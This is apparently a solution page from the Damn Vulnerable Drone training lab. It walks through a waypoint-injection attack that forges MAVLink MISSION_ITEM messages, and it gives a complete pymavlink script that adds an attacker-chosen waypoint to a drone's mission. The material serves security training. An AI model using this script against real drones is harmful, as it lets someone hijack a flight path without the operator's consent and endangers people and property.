# Waypoint Injection

**Category:** Injection

**Tagline:** *Inject a new waypoint into the drone's mission using a forged MISSION_ITEM MAVLink command.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Waypoint-Injection)

---

## Description

Waypoint injection allows an attacker to modify or insert new waypoints into the drone's mission plan without operator approval. This is done by sending a forged `MISSION_ITEM` MAVLink message to the flight controller, which defines a new waypoint with specific latitude, longitude, altitude, and behavior parameters.

If successful, the drone will treat the injected waypoint as part of its mission, even if it was not originally programmed by the Ground Control Station (GCS).

---

## Resources

- [pymavlink](https://pypi.org/project/pymavlink/)
- [MAVLink MISSION_ITEM](https://mavlink.io/en/messages/common.html#MISSION_ITEM)

---

## Solution Guide

### Step 1. Install pymavlink

```bash
pip install pymavlink
```

### Step 2. Create the Waypoint Injection Script

Save the following Python code as `waypoint_injection.py`:

```python
from pymavlink import mavutil
import time

def inject_waypoint(target_ip, target_port, lat, lon, alt):
    mav = mavutil.mavlink_connection(f'tcp:{target_ip}:{target_port}')
    mav.wait_heartbeat()
    print(f"Connected to drone (sys:{mav.target_system})")

    # Step 1: Get current mission count
    mav.mav.mission_request_list_send(mav.target_system, mav.target_component)
    msg = mav.recv_match(type='MISSION_COUNT', blocking=True, timeout=5)
    if not msg:
        print("Failed to get mission count")
        return
    current_count = msg.count
    print(f"Current mission has {current_count} items")

    # Step 2: Inject new waypoint at sequence 1 (after home)
    mav.mav.mission_item_send(
        mav.target_system,      # target system
        mav.target_component,   # target component
        1,                      # seq (sequence number)
        mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT,
        mavutil.mavlink.MAV_CMD_NAV_WAYPOINT,
        0,    # current
        1,    # autocontinue
        0,    # param1 (hold time)
        5,    # param2 (accept radius meters)
        0,    # param3 (pass radius)
        0,    # param4 (yaw)
        lat,  # latitude
        lon,  # longitude
        alt   # altitude
    )
    print(f"Injected waypoint at lat={lat}, lon={lon}, alt={alt}m")
    time.sleep(1)

if __name__ == '__main__':
    inject_waypoint(
        target_ip='10.13.0.3',
        target_port=5760,
        lat=37.7749,    # Target latitude
        lon=-122.4194,  # Target longitude
        alt=50.0        # Target altitude (meters AGL)
    )
```

### Step 3. Run the Script

```bash
python3 waypoint_injection.py
```

### Expected Outcome

The drone's next AUTO mission run will include the injected waypoint, causing it to navigate to the attacker-specified coordinates.
